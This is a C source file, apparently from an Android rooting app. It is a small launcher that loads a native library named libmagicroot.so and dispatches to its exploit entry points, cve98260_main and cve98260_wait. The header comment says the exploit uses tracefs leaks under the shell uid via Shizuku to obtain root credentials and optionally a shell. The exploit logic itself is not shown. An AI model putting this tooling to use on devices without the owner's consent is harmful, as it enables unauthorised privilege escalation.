/*
 * SPDX-License-Identifier: MIT
 * Copyright (C) 2026 woshigenm <woshigenm@gmail.com>
 */

/*
 * Launcher for the app's native library.
 *
 * The Android app cannot run the exploit in its own (untrusted_app) domain:
 * the tracefs leaks require the shell uid.  The UI therefore deploys this
 * launcher plus libmagicroot.so to /data/local/tmp and runs the launcher
 * through Shizuku, i.e. as uid 2000.
 *
 * The launcher only dlopens the library and dispatches:
 *   argv[0] == ""          -> the execing timer thread (exit quietly)
 *   argv[1] == "wait"      -> cve98260_wait(), the exec'd cred child
 *   otherwise              -> cve98260_main(), the exploit
 */
#define _GNU_SOURCE
#include <dlfcn.h>
#include <limits.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>

static const char *lib_path(void)
{
    static char buf[PATH_MAX];
    const char *env = getenv("CVE_SO");
    ssize_t n;

    if (env && *env)
        return env;
    n = readlink("/proc/self/exe", buf, sizeof(buf) - 1);
    if (n <= 0)
        return "./libmagicroot.so";
    buf[n] = 0;
    char *slash = strrchr(buf, '/');
    if (!slash)
        return "./libmagicroot.so";
    strcpy(slash + 1, "libmagicroot.so");
    return buf;
}

int main(int argc, char **argv)
{
    void *h;
    int (*run_main)(int, char **);
    int (*run_wait)(int);
    const char *so;

    if (argc > 0 && argv[0] && argv[0][0] == '\0')
        return 42;

    so = lib_path();
    h = dlopen(so, RTLD_NOW | RTLD_GLOBAL);
    if (!h) {
        fprintf(stderr, "dlopen %s failed: %s\n", so, dlerror());
        return 90;
    }
    run_main = (int (*)(int, char **))dlsym(h, "cve98260_main");
    run_wait = (int (*)(int))dlsym(h, "cve98260_wait");

    if (argc > 1 && !strcmp(argv[1], "wait")) {
        if (!run_wait) {
            fprintf(stderr, "cve98260_wait missing\n");
            return 91;
        }
        return run_wait(argc > 2 && !strcmp(argv[2], "shell"));
    }
    if (!run_main) {
        fprintf(stderr, "cve98260_main missing\n");
        return 92;
    }
    return run_main(argc, argv);
}
